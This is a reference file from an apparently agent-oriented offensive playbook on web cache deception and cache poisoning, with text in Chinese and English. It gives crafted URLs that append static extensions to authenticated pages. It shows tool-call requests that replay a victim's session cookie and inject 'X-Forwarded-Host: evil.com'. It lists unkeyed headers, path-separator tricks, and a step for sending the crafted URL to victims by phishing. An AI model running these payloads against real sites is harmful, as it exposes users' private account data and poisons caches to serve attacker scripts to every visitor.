# Web Cache Deception — 缓存欺骗/投毒 · 路径混淆 · Host 投毒细节

> 本文件是 `web-cache-deception` playbook 的**参考细节层**（P3 拆分产物）。薄核心 `SKILL.md` 只保留可执行核心（思路·执行契约·速查·核心概念·路径归一化·防御·测试清单）；**具体缓存欺骗/投毒请求构造、路径混淆变体、Host 头投毒细节、真实案例**在此处，按需 `Read`。

> 本文件内容为原版 playbook 细节（原 §2–§3、§5）随 P3 拆分下沉至此；薄核心仅保留对应清单指针。
## 2. CACHE DECEPTION — ATTACK METHODOLOGY

### Step 1: Identify Cacheable Path Patterns

CDNs typically cache by file extension:
```text
.css  .js  .jpg  .png  .gif  .svg  .ico
.woff .woff2  .ttf  .pdf  .json (sometimes)
```

### Step 2: Test Path Confusion


```text
# Append static extension to authenticated endpoint:
https://target.com/api/me/info.css
https://target.com/account/profile/x.js
https://target.com/settings/avatar.png
https://target.com/dashboard/data.json

# Path traversal style:
https://target.com/account/profile/..%2fstatic/app.css
```

### Step 3: Verify Caching


> **secbrowser 等价（落实「网页流执行适配」）**：
> - 受害者请求：`repeater.send {"method":"GET","url":"https://target.com/account/profile/x.css","headers":{"Cookie":"session=VICTIM"},"useBrowserSession":true}`
> - 首次 `X-Cache: MISS`、`Age: 0`；攻击者（不带 Cookie）再发一次
> - 第二次若 `X-Cache: HIT` 且响应含受害者认证内容 → 命中缓存欺骗

### Step 4: Deliver to Victim

Send the crafted URL to victim via phishing, message, or embed:
```
https://target.com/account/profile/tracking.gif
```

---

## 3. CACHE POISONING — ATTACK METHODOLOGY

### Unkeyed Input Discovery

Cache keys typically include: `Host`, URL path, query string.
These are typically NOT in the cache key: `X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Original-URL`, cookies, custom headers.


> **secbrowser 等价**：用 `repeater.send {"method":"GET","url":"https://target.com/page","headers":{"X-Forwarded-Host":"evil.com"}}` 观察 `evil.com` 是否被反射且被缓存（缓存投毒）。

### Common Unkeyed Headers

```text
X-Forwarded-Host      X-Forwarded-Scheme    X-Forwarded-Proto
X-Original-URL        X-Rewrite-URL         X-Host
X-Forwarded-Server    Forwarded             True-Client-IP
```

### Cache Poisoning via Host Header

```
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

→ Response: <link href="//evil.com/static/main.css">
→ Cached → all users load attacker's CSS/JS
```

## 5. CACHE POISONING REAL-WORLD PATTERN

### X-Forwarded-Host → Open Graph / Meta Tag Injection

```text
# Target page uses X-Forwarded-Host to generate meta tags:
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

# Response:
<meta property="og:image" content="https://evil.com/assets/logo.png">
# or:
<link rel="canonical" href="https://evil.com/">

# If response is cached → all users see evil.com references
# Impact: XSS via injected JS path, phishing via canonical redirect, SEO hijack
```

### Cache Deception with Path Separator Tricks


```text
# Semicolon (treated as path parameter by some frameworks):
/account/profile;.css

# Encoded separators:
/account/profile%2F.css

# Trailing dot/space:
/account/profile/.css
/account/profile .css
```
